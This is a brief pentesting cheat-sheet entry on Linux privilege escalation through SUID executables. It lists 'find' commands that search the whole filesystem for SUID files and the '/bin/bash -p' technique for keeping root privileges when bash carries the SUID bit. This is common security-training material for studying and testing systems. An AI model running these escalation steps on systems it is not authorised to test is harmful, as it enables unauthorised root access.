# Exploiting SUID Executables(bash, binary)
### Search for SUID files and exploit
* Search `find / -perm /4000 2>/dev/null` or  `find / -perm -u=s -type f 2>/dev/null`
* Exploit `ls -l /bin/bash` `/bin/bash -p`